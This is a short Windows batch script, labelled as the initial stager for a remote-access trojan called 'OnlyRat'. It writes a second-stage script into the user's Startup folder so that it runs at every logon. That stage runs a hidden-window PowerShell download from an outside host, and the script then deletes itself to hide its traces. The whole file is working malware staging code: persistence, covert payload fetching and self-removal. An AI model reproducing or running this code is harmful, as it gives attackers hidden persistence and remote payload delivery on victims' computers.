@echo off
@REM Initial stagger for OnlyRat
@REM Created by : COSMO
@REM move into startup directory
@REM Get the initial directory
set "INITIALPATH=%cd%"
cd C:/Users/%username%/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup
@REM write payloads to startup
(echo powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri cdn.truefilesize.com/test/test-5mb.bin -OutFile poc.bin")> stage2.cmd
powershell ./stage2.cmd
cd "%INITIALPATH%"
del initial.cmd
